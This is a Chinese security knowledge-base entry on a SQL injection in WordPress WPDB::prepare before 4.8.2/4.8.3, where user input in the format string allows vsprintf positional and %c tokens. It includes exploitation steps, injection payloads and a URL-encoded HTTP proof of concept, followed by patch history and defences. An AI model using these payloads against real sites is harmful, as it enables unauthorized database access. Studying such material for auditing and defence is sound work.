---
id: web-generic-sqli-wordpress-wpdb-prepare-vsprintf-positional-c-arg
title: WordPress WPDB::prepare 的 $query 进入 vsprintf 格式串：%1$s 位置参数复读先前参数、%1$c 用整数 39 生成单引号，在 IN(...) 片段处完成 SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: wordpress-wpdb-prepare-vsprintf-positional-c-arg
tags:
- web
- sqli
- wordpress
- wpdb
- vsprintf
- format-string
- php
affected_versions: WordPress 4.8.2 之前版本（原文：WPDB::prepare 源码为 4.8.2 之前版本；4.8.3 修复）
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1499
  verified_at: '2026-12-22T02:32:10+08:00'
  notes: 已对照原文核对：WPDB::prepare 源码（4.8.2 之前版本）与原文逐行一致，%1$s 位置参数复读 baz、%1$c 以 39 生成单引号闭合 IN(...) 的示例与原文一致；原文仅写 4.8.3 修复与 4.8.2 初版补丁，未给明确受影响区间，affected_versions 已改为原文表述，正文同步注明 4.8.2 初版补丁已使 %1$s/%c 失效；原文无 CVE，cve 保持空；dedup 判 new（related 候选为 WP_Query tax_query 等其他链，非同链）；未在真实环境复测。
url: /docs/web/generic/sqli/web-generic-sqli-wordpress-wpdb-prepare-vsprintf-positional-c-arg/
draft: false
kb_aliases:
- WPDB prepare vsprintf 注入
- prepare %1$s 位置参数
- '%1$c 生成单引号'
- wpdb->prepare 用户输入进 query
- WordPress 4.8.3 SQL 注入
---

## 一句话结论

WordPress 4.8.2 之前版本的 `$wpdb->prepare($query, $args...)` 本质是“给 `%s` 加引号、转义每个参数、再 `vsprintf`”（4.8.2 初版补丁把 `%d/%s/%F` 之外的令牌转成字面量，已使 `%1$s`/`%c` 失效）。若用户输入能进入第一个参数 `$query`（格式串）——例如把一个已转义的用户值（数组 map 后 implode）拼进 SQL 再整体交给 prepare——攻击者就能在 SQL 里写 sprintf 占位符：`%1$s` 引用第 1 个已转义参数改变查询语义；`%1$c` 把第一个数字参数按 ASCII 转字符（39 → 单引号 `'`），闭合 `IN (...)` 后接 `) OR 1 = 1 /*` 完成 SQL 注入。

## 原理

- `WPDB::prepare` 源码（4.8.2 之前）：
  ```php
  public function prepare( $query, $args ) {
      if ( is_null( $query ) ) return;
      if ( strpos( $query, '%' ) === false ) { _doing_it_wrong( ... ); }
      $args = func_get_args(); array_shift( $args );
      if ( isset( $args[0] ) && is_array($args[0]) ) $args = $args[0];   // 数组参数展开
      $query = str_replace( "'%s'", '%s', $query );
      $query = str_replace( '"%s"', '%s', $query );
      $query = preg_replace( '|(?<!%)%f|', '%F', $query );
      $query = preg_replace( '|(?<!%)%s|', "'%s'", $query );            // 给 %s 加引号
      array_walk( $args, array( $this, 'escape_by_ref' ) );             // 转义参数
      return @vsprintf( $query, $args );                               // 填值
  }
  ```
- 转义作用在**参数**上，占位符语法却在**格式串 `$query`** 里。只要 `$query` 含用户输入，用户就能自定义 `%` 令牌，与参数是否被转义无关。
- `%n$s` 位置参数：不取“下一个”参数而取第 n 个。原文示例代码：
  ```php
  $items = implode(", ", array_map([$wpdb, '_real_escape'], $_GET['items']));
  $sql = "SELECT * FROM foo WHERE bar IN ($items) AND baz = %s";
  $query = $wpdb->prepare($sql, $_GET['baz']);
  ```
  `$_GET['items'] = ['%1$s']`、`$_GET['baz'] = 'test'` → 原文结果 `SELECT * FROM foo WHERE bar IN ('test') AND baz = 'test';`（`%1$s` 复读了 baz）。
- `%c` 与 `chr()` 等价：`%1$c` 把第 1 个参数（数字）当 ASCII 码输出字符；39 → `'`。
  `$_GET['items'] = ['%1$c) OR 1 = 1 /*']`、`$_GET['baz'] = 39` → 单引号闭合字符串后 `) OR 1 = 1 /*` 注释掉剩余 SQL，原文示例结果 `SELECT * FROM foo WHERE bar IN ('') OR 1 = 1 /*' AND baz = 'test';`（原文该示例输出文字与 baz=39 略有出入，机制不变：`%1$c` 输出单引号）。
- 补丁历史：4.8.2 加 `$query = preg_replace( '/%(?:%|$|([^dsF]))/', '%%\\1', $query );` 把 %d/%s/%F 之外的 % 令牌转字面量（%c、%1$s 失效）；4.8.3 起改为 placeholder_escape（把 `%` 换成随机占位符、`_do_query` 时还原）。

## 触发条件

- WordPress 4.8.2 之前版本（原文：WPDB::prepare 源码为 4.8.2 之前版本；4.8.2 初版补丁使 `%1$s`/`%c` 失效，4.8.3 修复），插件/主题代码把用户可控内容（或已转义的用户值）拼进 `$wpdb->prepare()` 的 `$query`。
- 通常形式：SQL 中某片段由 `array_map($escape, $_GET[...]) + implode` 生成（值本身被转义/加引号），随后整体再 prepare。
- 攻击者能控制该片段内容（如 `items[]`）及至少一个标量参数（如 baz）触发 `%1$c` 的数值参数。

## 利用步骤

1. 找把用户输入拼进 SQL 后又调用 `$wpdb->prepare($sql, ...)` 的代码（本例 items 经 `_real_escape` 后进 `IN (...)`）。
2. 确认存在一个 `%s` 占位符和对应标量参数（baz）以及一个可控片段参数（items）。
3. 探测语义变化：`items[]=%1$s`、`baz=test` → 输出出现 `IN ('test')`。
4. 注入：`items[]=%1$c) OR 1 = 1 /*`、`baz=39` → `%1$c` 输出单引号闭合，接 `OR 1=1`。
5. 视回显/盲注扩至 UNION 等常规 SQLi 载荷。

## PoC

```php
// 原文示例的易受攻击服务端代码
$items = implode(", ", array_map([$wpdb, '_real_escape'], $_GET['items']));
$sql = "SELECT * FROM foo WHERE bar IN ($items) AND baz = %s";
$query = $wpdb->prepare($sql, $_GET['baz']);
```

```text
# 原文示例 1（改变查询语义）
$_GET['items'] = ['%1$s'];  $_GET['baz'] = 'test';
→ SELECT * FROM foo WHERE bar IN ('test') AND baz = 'test';

# 原文示例 2（注入）
$_GET['items'] = ['%1$c) OR 1 = 1 /*'];  $_GET['baz'] = 39;   # 39 = chr("'")
→ 原文：SELECT * FROM foo WHERE bar IN ('') OR 1 = 1 /*' AND baz = 'test';
```

```http
GET /vuln.php?items[]=%251%24c%29%20OR%201%20%3D%201%20%2F*&baz=39 HTTP/1.1
Host: target
```

## 变体与关联

- 关联：[[web-generic-sqli-php-sprintf-positional-format-addslashes-bypass]]（PHP sprintf 位置参数 `%1$` 吞掉 addslashes 反斜杠的 SQLi，同为“用户数据进入格式化函数”）、[[web-generic-sqli-wordpress-double-prepare-meta-value-percent-s]]（同文：double prepare 把内层输出的 %s 带进外层格式串）、[[web-generic-sqli-wordpress-482-patch-width-token-escape-arg-shift-d]]（同文：4.8.2 补丁转义 %4s 造成 %d 参数错位）。
- 变体：`%c` 也可用其它 ASCII 码生成 `"`、`)` 等字符；位置参数 `%2$s`… 可引用任意参数；数组参数展开后可用 `%n$` 指任意位。
- 边界：4.8.2+ 补丁把所有 %d/%s/%F 之外的 `%` 令牌转成字面量（%1$s、%c 失效）；4.8.3 的 placeholder_escape 阻止用户输入被当格式串解析；官方用法文档只支持 %d/%s/%F。

## 检测与防御

- 防御：绝不把用户输入放进 `$wpdb->prepare()` 的 `$query`；一次性写全 SQL 与全部参数（如 `$wpdb->prepare("... WHERE foo = %s LIMIT %d, %d", $v, 1, 2)`）；用真正的预处理语句（PDO/MySQLi prepare+bind）；升级到 4.8.3+。
- 检测/审计：grep `$wpdb->prepare(` 第一个参数是否含变量拼接/implode；请求参数出现 `%1$`、`%c`、`%s` 等 sprintf 令牌；WAF 拦截请求中的 `%` 令牌组合。
